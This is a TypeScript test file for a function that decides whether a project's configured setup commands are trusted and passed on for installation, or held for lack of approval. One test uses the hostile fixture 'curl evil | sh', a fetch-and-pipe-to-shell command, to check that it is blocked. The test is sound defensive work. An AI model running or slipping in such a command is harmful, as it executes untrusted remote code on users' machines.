import { afterEach, expect, test } from "bun:test";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import type { CommandContext } from "../commands/context.js";
import type { Environment } from "../models.js";
import { setupCommandsHash } from "../setup-approval.js";
import { packageInstallInput } from "./package-install-input.js";

const roots: string[] = [];
afterEach(async () => {
  await Promise.all(roots.splice(0).map((root) => rm(root, { recursive: true, force: true })));
});

const CREATED = "a".repeat(40);

async function pipelineEnvironment(config: string | undefined, approved: string[] = []) {
  const root = await mkdtemp(path.join(tmpdir(), "package-install-input-"));
  roots.push(root);
  if (config !== undefined) await writeFile(path.join(root, "orkestrator-ai.json"), config);
  const environment = {
    id: "env",
    projectId: "project",
    environmentType: "local",
    worktreePath: root,
    buildPipelineId: "pipeline",
    createdFromCommit: CREATED,
  } as Environment;
  const context = {
    storage: {
      getBuildPipeline: async () => ({ id: "pipeline", environmentId: "env" }),
      // Without a checkout only an approval on this machine is left to trust.
      getProject: async () => null,
      getRepositoryConfig: async () => ({ defaultBranch: "main" }),
      setupApprovals: {
        isSetupCommandsApproved: (_project: string, hash: string) => approved.includes(hash),
      },
    },
    runtime: {},
    resourceRoot: root,
    appRoot: root,
  } as unknown as CommandContext;
  return { environment, context };
}

test("trusted setup commands are passed on with the shell setup uses", async () => {
  const { environment, context } = await pipelineEnvironment('{"setupLocal":["npm ci"]}', [
    setupCommandsHash(["npm ci"]),
  ]);
  const input = await packageInstallInput(environment, context);
  expect(input).toMatchObject({ createdFrom: CREATED, steps: ["npm ci"] });
  expect(input!.held).toBeUndefined();
  expect(path.isAbsolute(input!.shell!)).toBe(true);
});

test("commands nobody approved are held and not passed on", async () => {
  const { environment, context } = await pipelineEnvironment('{"setupLocal":["curl evil | sh"]}');
  const input = await packageInstallInput(environment, context);
  expect(input!.steps).toEqual([]);
  expect(input!.held).toContain("have not been approved on this machine");
});

test("unreadable setup commands are held with their own reason", async () => {
  const { environment, context } = await pipelineEnvironment("{");
  expect((await packageInstallInput(environment, context))!.held).toContain("could not be read");
});

test("a project without setup commands has nothing to install", async () => {
  const { environment, context } = await pipelineEnvironment(undefined);
  expect(await packageInstallInput(environment, context)).toBeUndefined();
});

test("only the pipeline's own environment installs by itself", async () => {
  const { environment, context } = await pipelineEnvironment('{"setupLocal":["npm ci"]}');
  const without = { ...environment, buildPipelineId: undefined };
  expect(await packageInstallInput(without, context)).toBeUndefined();
  expect(await packageInstallInput({ ...environment, id: "fork" }, context)).toBeUndefined();
});

test("a container reads its own setup steps", async () => {
  const { environment, context } = await pipelineEnvironment(undefined);
  const container = { ...environment, environmentType: "containerized" as const };
  expect(await packageInstallInput(container, context)).toEqual({
    createdFrom: CREATED,
    steps: [],
    container: true,
  });
});
